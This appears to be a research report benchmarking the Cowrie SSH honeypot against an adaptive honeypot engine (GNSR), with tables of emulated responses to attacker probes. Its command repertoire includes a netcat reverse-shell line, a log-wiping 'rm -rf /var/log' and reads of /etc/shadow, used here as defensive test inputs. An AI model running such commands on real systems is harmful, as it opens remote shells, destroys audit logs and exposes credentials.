# Task 4.9 — Cowrie as the static baseline

Generated: 2026-10-10T18:56:22+00:00

The scope (Task 4.2) asks for a **static/dumb honeypot baseline**. Cowrie is the
reference implementation of that class, and it is the baseline a reviewer will
expect. This measures what it does and does not do on the same input as the GNSR
engine.

## Method

- **Repertoire** — the same 13 commands used for the interactive demo, in order.
- **Determinism** — the repertoire is replayed in a second session. A static
  honeypot returns byte-identical answers; that is the property being checked.
- **Context adaptation** — a probe command is issued in a cold session and again
  after a behaviourally related priming sequence. An adaptive honeypot has a
  reason to change its answer; a static one has none.

- Cowrie is driven over SSH (it is a real server). GNSR is driven in-process
  through `LiveSessionEngine`, so the comparison needs no running adapter.

## Headline

| system | deterministic | adapts to context |
|---|---|---|
| Cowrie (stock) | 100% | 0% |
| GNSR engine | 100% | 40% |

**Deterministic** is the fraction of commands whose answer is unchanged when the
same command is issued again. **Adapts** is the fraction of probes whose answer
changes with session context.

## Context adaptation, case by case

| case | probe | Cowrie cold | Cowrie primed | adapted |
|---|---|---|---|---|
| credential access | `cat /etc/shadow` | root:$6$4aOmWdpJ$/kyPOik9rR0kSLyABIYNXgg/Uq… | root:$6$4aOmWdpJ$/kyPOik9rR0kSLyABIYNXgg/Uq… | **no** |
| network path | `ip route` | -bash: ip: command not found | -bash: ip: command not found | **no** |
| persistence hook | `systemctl status backup-agent` | -bash: systemctl: command not found | -bash: systemctl: command not found | **no** |
| lateral movement | `cat /root/internal_hosts.txt` | cat: /root/internal_hosts.txt: No such file… | cat: /root/internal_hosts.txt: No such file… | **no** |
| discovery surface | `ls -la` | drwx------ 1 root root 4096 2024-06-12 00:0… | drwx------ 1 root root 4096 2024-06-12 00:0… | **no** |

## The same probes under GNSR

| case | probe | cold | primed | adapted |
|---|---|---|---|---|
| credential access | `cat /etc/shadow` | cat: /etc/shadow: Permission denied | root:$6$demo$synthetic-hash-not-usable:2000… | **yes** |
| network path | `ip route` | default via 10.0.0.1 dev eth0 | default via 10.0.0.1 dev eth0 | no |
| persistence hook | `systemctl status backup-agent` | backup-agent.service - nightly backup agent… | backup-agent.service - nightly backup agent… | no |
| lateral movement | `cat /root/internal_hosts.txt` | 10.0.4.8 fileserver ⏎ 10.0.4.12 db-staging | 10.0.4.8 fileserver ⏎ 10.0.4.12 db-staging … | **yes** |
| discovery surface | `ls -la` | .bashrc  .profile  services.txt  system-inf… | .bashrc  .profile  services.txt  system-inf… | no |

## Repertoire, side by side

| command | Cowrie | GNSR |
|---|---|---|
| `whoami` | root | root |
| `id` | uid=0(root) gid=0(root) groups=0(root) | uid=0(root) gid=0(root) groups=0(root) |
| `uname -a` | Linux web-01 6.1.0-21-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6… | Linux web-01 5.15.0-1031-azure #39-Ubuntu SMP x86_64 GNU/Li… |
| `ls -la` | drwx------ 1 root root 4096 2024-06-12 00:00 . ⏎ drwxr-xr-x… | .bashrc  .profile  services.txt  system-info.txt  users.txt |
| `cat /etc/passwd` | root:x:0:0:root:/root:/bin/bash ⏎ daemon:x:1:1:daemon:/usr/… | root:x:0:0:root:/root:/bin/bash ⏎ www-data:x:33:33:www-data… |
| `cat /etc/shadow` | root:$6$4aOmWdpJ$/kyPOik9rR0kSLyABIYNXgg/UqlWX3c1eIaovOLWph… | cat: /etc/shadow: Permission denied |
| `sudo -l` | sudo: illegal option -- l ⏎ sudo: Only one of the -e, -h, -… | User root may run the following commands on web-01: ⏎ (ALL)… |
| `ps aux` |  | PID TTY          TIME CMD ⏎ 1 ?        00:00:01 init ⏎ 82 p… |
| `ip route` | -bash: ip: command not found | default via 10.0.0.1 dev eth0 |
| `systemctl status backup-agent` | -bash: systemctl: command not found | backup-agent.service - nightly backup agent ⏎ Loaded: loade… |
| `cat /root/internal_hosts.txt` | cat: /root/internal_hosts.txt: No such file or directory | 10.0.4.8 fileserver ⏎ 10.0.4.12 db-staging |
| `nc -e /bin/sh 10.0.4.8 4444` | nc: invalid option -- 'e' ⏎ usage: nc [-46CDdFhklNnrStUuvZz… | Connecting to 10.0.4.8... ⏎ Connection established (simulat… |
| `rm -rf /var/log` |  | rm: operation recorded in simulated shell; no filesystem wa… |

## What this shows

- Cowrie answers **every** command from a fixed emulated filesystem. The answer is
  a pure function of the command string, so it is identical across sessions and
  identical under any preceding context. That is exactly the property the project
  scope calls "dumb".
- The GNSR engine's answer is a function of the **accumulated session belief**, so
  the same command can be denied in one context and served in another. That is the
  adaptive-deception claim, and it is measurable as a difference in this table.
- Cowrie is nevertheless a **stronger** baseline than our own virtual host on raw
  fidelity: its honeyfs is a real Debian image with hundreds of files, against the
  11-file surface the GNSR `VirtualHost` fabricates. The comparison is about
  adaptation, not about filesystem realism.
- Cowrie surfaces **no inferred intent** — there is no tactic, technique, or
  confidence anywhere in its output, because it does not classify. The
  `[defender]` line has no counterpart.

## Limitations

- Adaptation is measured by string difference on one probe per case. It shows the
  response *changes* with context; it does not show the change is *better*. That is
  the Task 4.4 closed loop's job.
- The priming sequences are hand-chosen. A larger, replay-derived set would be
  stronger evidence.
